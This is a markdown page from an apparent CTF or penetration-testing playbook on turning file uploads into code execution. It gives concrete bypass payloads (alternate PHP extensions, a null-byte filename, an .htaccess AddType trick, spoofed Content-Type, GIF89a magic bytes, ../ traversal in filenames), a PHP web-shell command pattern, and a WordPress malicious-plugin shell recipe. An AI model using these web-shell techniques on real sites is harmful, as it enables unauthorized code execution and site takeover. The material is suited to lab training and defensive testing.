# Path: file upload → code execution

Use when: avatar, attachment, document, plugin, theme upload. CWE-434.
Note: [file-upload](../05-injection/file-upload.md). Shells: `scripts/web/shells/`.

## 1. Upload something harmless and find it
Upload `a.txt` / a real `a.png`.
| You see | Go |
|---|---|
| a URL to the file (`/uploads/a.png`) | §2 |
| no URL | look in the HTML/JSON response, `/uploads/`, `/static/uploads/`, `/files/` ([recon-leak §3](recon-leak.md#3-directory-listings)); renamed? (hash/uuid in the response) |
| upload is a **plugin/tool** that the app later **runs by name** | [cmdi §7](cmdi.md#7-the-injection-isnt-where-you-type-it) PATH hijack (inj10) |
| the file is parsed (XML/SVG/DOCX/CSV) | [file-read §B](file-read.md#b-xml-input-xxe) |
| the file is unpickled / unserialized | [deserialization](deserialization.md) |

## 2. Will the server execute it? (stack decides the extension)
PHP site → upload `x.php` with `<?php echo 7*7; ?>`, open it.
| You see | Go |
|---|---|
| `49` | executable → upload `shell.php` → `?c=cat /flag/flag` → done |
| the source as text / download | uploaded but not executed → §3 |
| "file type not allowed" | §3 |
| Python/Node app | uploads aren't executed by default → look for **path traversal in the filename** (`../templates/x.html` → SSTI, `../app/static/…`) or a feature that runs/imports the file |

## 3. Get past the check (one change at a time)
| Check that rejects you | Try |
|---|---|
| extension denylist | `.phtml`, `.php5`, `.phar`, `.pHp`, `x.php.` , `x.php%00.png` (old) |
| extension allowlist, Apache | upload `.htaccess` with `AddType application/x-httpd-php .png` (`shells/htaccess-php-png.txt`) then `x.png` with PHP |
| `Content-Type` check | send `Content-Type: image/png` with the PHP body |
| magic-bytes check | start the file with `GIF89a;` (`shells/shell.phtml`) |
| image re-processing | PHP in EXIF comment survives some; else pair with LFI include ([file-read §A3](file-read.md#a3-php-include--source--rce)) |
| filename sanitised but stored as-is in the path | `../` in the filename (Burp) → write outside the upload dir |

## 4. Shell works
`?c=id` → `uid=` → `cat /flag/flag` → not there? [find-the-flag](../11-post-exploitation/find-the-flag.md);
real shell: [reverse-shells](../11-post-exploitation/reverse-shells.md). WordPress admin = upload a plugin:
`python scripts/web/wp_plugin_shell.py`, or by hand: a `shell.php` with a `/* Plugin Name: x */`
header, `zip x.zip shell.php`, Plugins → Add New → Upload → `/wp-content/plugins/x/shell.php?c=id`
([wordpress](../08-vuln-apps/wordpress.md)).
